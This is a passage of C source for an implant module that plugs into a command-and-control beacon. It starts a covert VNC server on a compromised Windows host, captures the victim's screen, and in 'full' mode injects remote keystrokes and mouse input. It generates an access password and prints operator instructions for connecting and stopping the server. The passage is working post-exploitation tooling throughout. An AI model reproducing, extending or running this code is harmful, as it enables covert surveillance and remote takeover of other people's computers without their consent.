    if (keysym >= 0x20 && keysym <= 0x7E)
    {
        short scan = ((vk_key_scan_t)ctx->api.vk_key_scan)((char)keysym);
        if (scan == -1)
            return;
        vk = (DWORD)(scan & 0xFF);
        shifted = (scan & 0x0100) ? 1 : 0;
    }
    else
    {
        switch (keysym)
        {
        case 0xFF0D:
            vk = VK_RETURN;
            break;
        case 0xFF08:
            vk = VK_BACK;
            break;
        case 0xFF09:
            vk = VK_TAB;
            break;
        case 0xFF1B:
            vk = VK_ESCAPE;
            break;
        case 0xFF50:
            vk = VK_HOME;
            break;
        case 0xFF51:
            vk = VK_LEFT;
            break;
        case 0xFF52:
            vk = VK_UP;
            break;
        case 0xFF53:
            vk = VK_RIGHT;
            break;
        case 0xFF54:
            vk = VK_DOWN;
            break;
        case 0xFF55:
            vk = VK_PRIOR;
            break;
        case 0xFF56:
            vk = VK_NEXT;
            break;
        case 0xFF57:
            vk = VK_END;
            break;
        case 0xFF63:
            vk = VK_INSERT;
            break;
        case 0xFFFF:
            vk = VK_DELETE;
            break;
        case 0xFFE1:
        case 0xFFE2:
            vk = VK_SHIFT;
            break;
        case 0xFFE3:
        case 0xFFE4:
            vk = VK_CONTROL;
            break;
        case 0xFFE7:
        case 0xFFE8:
        case 0xFFE9:
        case 0xFFEA:
            vk = VK_MENU;
            break;
        case 0xFFEB:
        case 0xFFEC:
            vk = VK_LWIN;
            break;
        default:
            return;
        }
    }
    if (!vk)
        return;
    if (shifted)
        ((keybd_event_t)key)(VK_SHIFT, 0, 0, 0);
    ((keybd_event_t)key)((BYTE)vk, 0, 0, 0);
    ((keybd_event_t)key)((BYTE)vk, 0, KEYEVENTF_KEYUP, 0);
    if (shifted)
        ((keybd_event_t)key)(VK_SHIFT, 0, KEYEVENTF_KEYUP, 0);
}

static void serve_client(SOCKET client, vnc_ctx_t *ctx)
{
    char msg[32];
    int running = 1;
    unsigned char prev_mask = 0;
    wait_for_object_t wait_fn = (wait_for_object_t)ctx->api.wait_for_single_object;
    HANDLE stop_event = (HANDLE)((open_event_t)ctx->api.open_event)(EVENT_MODIFY_STATE, FALSE, ctx->event_name);
    select_t do_select = (select_t)__imp_select;
    ioctlsocket_t do_ioctl = (ioctlsocket_t)__imp_ioctlsocket;
    recv_t do_recv = (recv_t)__imp_recv;

    if (!rfb_handshake(client, ctx))
    {
        close_handle(stop_event);
        ((closesocket_t)__imp_closesocket)(client);
        return;
    }
    memzero(ctx->previous, (SIZE_T)ctx->frame_bytes);
    while (running)
    {
        fd_set readfds;
        struct timeval timeout;
        int readable = 0;
        unsigned long mode = 0;

        FD_ZERO(&readfds);
        FD_SET(client, &readfds);
        timeout.tv_sec = 0;
        timeout.tv_usec = DVNC_POLL_MS * 1000;
        readable = do_select(0, &readfds, NULL, NULL, &timeout);
        if (readable <= 0)
        {
            if (wait_fn && stop_event)
            {
                DWORD wait_result = wait_fn(stop_event, 0);
                if (wait_result == WAIT_OBJECT_0)
                    break;
            }
            continue;
        }
        if (do_recv(client, msg, 1, 0) <= 0)
            break;
        switch (msg[0])
        {
        case 0:
            running = sock_recv_fill(client, msg, 19);
            break;
        case 2:
        {
            int count = 0;
            if (!sock_recv_fill(client, msg, 3))
            {
                running = 0;
                break;
            }
            count = (((unsigned char)msg[1]) << 8) | (unsigned char)msg[2];
            while (count-- > 0)
            {
                if (!sock_recv_fill(client, msg, 4))
                {
                    running = 0;
                    break;
                }
            }
            break;
        }
        case 3:
            if (sock_recv_fill(client, msg, 9))
                send_framebuffer_update(client, ctx, msg[1] ? 1 : 0);
            else
                running = 0;
            break;
        case 4:
            if (sock_recv_fill(client, msg, 7) && ctx->full_control)
                rfb_key_event(ctx, msg);
            break;
        case 5:
            if (sock_recv_fill(client, msg, 5) && ctx->full_control)
                rfb_pointer_event(ctx, msg, &prev_mask);
            break;
        case 6:
            running = sock_recv_fill(client, msg, 7);
            break;
        default:
            running = 0;
            break;
        }
        (void)mode;
    }
    close_handle(stop_event);
    ((closesocket_t)__imp_closesocket)(client);
}

static DWORD WINAPI vnc_server_thread(void *arg)
{
    vnc_ctx_t *ctx = (vnc_ctx_t *)arg;
    unsigned int pin_id = ctx ? ctx->pin_id : 0;
    api_t *api = &ctx->api;
    wait_for_object_t wait_fn = (wait_for_object_t)api->wait_for_single_object;
    HANDLE stop_event = NULL;

    if (api->create_event)
        stop_event = ((create_event_t)api->create_event)(NULL, TRUE, FALSE, ctx->event_name);
    if (!ctx->frame || !ctx->previous)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] frame buffers missing\n");
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        ((closesocket_t)__imp_closesocket)(ctx->listener);
        heap_drop(ctx);
        BofFreeSectionsAndExitThread(pin_id, 0);
        return 0;
    }
    while (1)
    {
        SOCKET client = INVALID_SOCKET;
        struct sockaddr_in peer;
        int peer_len = (int)sizeof(peer);

        if (wait_fn && stop_event)
        {
            DWORD wait_result = wait_fn(stop_event, DVNC_POLL_MS);
            if (wait_result == WAIT_OBJECT_0)
                break;
        }
        client = ((accept_t)__imp_accept)(ctx->listener, (struct sockaddr *)&peer, &peer_len);
        if (client == INVALID_SOCKET)
        {
            ((void (WINAPI *)(DWORD))__imp_Sleep)(50);
            continue;
        }
        serve_client(client, ctx);
    }
    close_handle(stop_event);
    ((closesocket_t)__imp_closesocket)(ctx->listener);
    heap_drop(ctx->frame);
    heap_drop(ctx->previous);
    heap_drop(ctx);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] vnc server stopped\n");
    BofFreeSectionsAndExitThread(pin_id, 0);
    return 0;
}

static void go_serve(const char *args)
{
    char tokens[8][32];
    int token_count = 0;
    int port = DVNC_DEFAULT_PORT;
    int full_control = 0;
    api_t api;
    vnc_ctx_t *ctx = NULL;
    wsastartup_t wsa = (wsastartup_t)__imp_WSAStartup;
    wsasocket_t mksock = (wsasocket_t)__imp_WSASocketA;
    bind_t do_bind = (bind_t)__imp_bind;
    listen_t do_listen = (listen_t)__imp_listen;
    htons_t do_htons = (htons_t)__imp_htons;
    htonl_t do_htonl = (htonl_t)__imp_htonl;
    setsockopt_t set_opt;
    WSADATA wsa_data;
    struct sockaddr_in local;
    int reuse = 1;
    HANDLE thread = NULL;

    parse_tokens(args, tokens, &token_count);
    if (token_count > 1)
        port = token_int(tokens[1], DVNC_DEFAULT_PORT);
    if (token_count > 2 && (tokens[2][0] == 'f' || tokens[2][0] == 'F'))
        full_control = 1;
    if (port <= 0 || port > 65535)
        port = DVNC_DEFAULT_PORT;
    char chosen_pass[9] = {0};
    if (token_count > 3 && tokens[3][0])
    {
        for (int i = 0; i < 8 && tokens[3][i]; i++) chosen_pass[i] = tokens[3][i];
    }
    else
    {
        gen_password(chosen_pass);
    }

    fill_api(&api);
    if (!api.get_dc || !api.bit_blt || !api.get_dibits || !api.wait_for_single_object)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] required APIs not resolvable\n");
        return;
    }
    if (!wsa || !mksock || !do_bind || !do_listen || !do_htons || !do_htonl)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] winsock symbols missing\n");
        return;
    }
    if (wsa(0x0202, &wsa_data) != 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] WSAStartup failed\n");
        return;
    }

    ctx = (vnc_ctx_t *)heap_get(sizeof(vnc_ctx_t));
    if (!ctx)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] heap failed for context\n");
        return;
    }
    memzero(ctx, sizeof(*ctx));
    ctx->api = api;
    ctx->full_control = full_control;
    ctx->port = port;
    for (int i = 0; i < 9; i++) ctx->password[i] = chosen_pass[i];
    make_event_name(ctx->event_name, sizeof(ctx->event_name));
    ctx->screen_w = ((getsystemmetrics_t)api.get_system_metrics)(0);
    ctx->screen_h = ((getsystemmetrics_t)api.get_system_metrics)(1);
    if (ctx->screen_w <= 0 || ctx->screen_h <= 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] no desktop session on this host\n");
        heap_drop(ctx);
        return;
    }
    ctx->frame_w = ctx->screen_w / 2;
    ctx->frame_h = ctx->screen_h / 2;
    if (ctx->frame_w < 64)
        ctx->frame_w = 64;
    if (ctx->frame_h < 64)
        ctx->frame_h = 64;
    ctx->frame_bytes = ctx->frame_w * ctx->frame_h * 2;
    ctx->frame = (unsigned short *)heap_get((SIZE_T)ctx->frame_bytes);
    ctx->previous = (unsigned short *)heap_get((SIZE_T)ctx->frame_bytes);
    if (!ctx->frame || !ctx->previous)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] heap failed for frame buffers\n");
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        heap_drop(ctx);
        return;
    }

    ctx->listener = mksock(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    if (ctx->listener == INVALID_SOCKET)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] socket failed\n");
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        heap_drop(ctx);
        return;
    }
    set_opt = (setsockopt_t)api.setsockopt;
    if (set_opt)
        ((setsockopt_t)set_opt)(ctx->listener, SOL_SOCKET, 0x0004, (const char *)&reuse, (int)sizeof(reuse));
    memzero(&local, sizeof(local));
    local.sin_family = AF_INET;
    local.sin_addr.s_addr = do_htonl(0);
    local.sin_port = do_htons((unsigned short)port);
    if (do_bind(ctx->listener, (struct sockaddr *)&local, (int)sizeof(local)) != 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] bind :%d failed (in use or blocked)\n", port);
        ((closesocket_t)__imp_closesocket)(ctx->listener);
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        heap_drop(ctx);
        return;
    }
    if (do_listen(ctx->listener, 1) != 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] listen failed\n");
        ((closesocket_t)__imp_closesocket)(ctx->listener);
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        heap_drop(ctx);
        return;
    }

    ctx->pin_id = BofPinSections();
    if (!ctx->pin_id)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] section pin failed\n");
        ((closesocket_t)__imp_closesocket)(ctx->listener);
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        heap_drop(ctx);
        return;
    }
    thread = ((make_thread_t)__imp_CreateThread)(NULL, 0, vnc_server_thread, ctx, 0, NULL);
    if (!thread)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] CreateThread failed\n");
        BofUnpinSections(ctx->pin_id);
        ((closesocket_t)__imp_closesocket)(ctx->listener);
        heap_drop(ctx->frame);
        heap_drop(ctx->previous);
        heap_drop(ctx);
        return;
    }
    close_handle(thread);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] RFB serving :%d as %s (%dx%d frame)\n",
                 port, full_control ? "full" : "view-only", ctx->frame_w, ctx->frame_h);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] VNC auth password: %s\n", ctx->password);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] connect: vncviewer <rhost>:%d | stop: bof_run desktop_vnc <beacon> stop\n", port);
}

static void go_stop(void)
{
    api_t api;
    HANDLE stop_event;
    fill_api(&api);
    if (!api.open_event || !api.set_event)
    {
        BeaconPrintf(CALLBACK_ERROR, "[dvnc] event APIs missing\n");
        return;
    }
    char event_name[64];
    make_event_name(event_name, sizeof(event_name));
    stop_event = ((open_event_t)api.open_event)(EVENT_MODIFY_STATE, FALSE, event_name);
    if (!stop_event)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] no active vnc server found\n");
        return;
    }
    ((set_event_t)api.set_event)(stop_event);
    close_handle(stop_event);
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] stop signalled\n");
}

void go(char *args, int alen)
{
    char tokens[8][32];
    int token_count = 0;

    (void)alen;
    parse_tokens(args, tokens, &token_count);
    if (token_count == 0)
    {
        BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] usage: snap [scale] | serve [port] [view|full] [password] | stop\n");
        return;
    }
    if (tokens[0][0] == 's' || tokens[0][0] == 'S')
    {
        if (tokens[0][1] == 't' || tokens[0][1] == 'T')
        {
            go_stop();
            return;
        }
        if (tokens[0][1] == 'n' || tokens[0][1] == 'N')
        {
            go_snap(args);
            return;
        }
        go_serve(args);
        return;
    }
    if (tokens[0][0] == 't' || tokens[0][0] == 'T')
    {
        go_stop();
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[dvnc] unknown mode '%s' (snap|serve|stop)\n", tokens[0]);
}
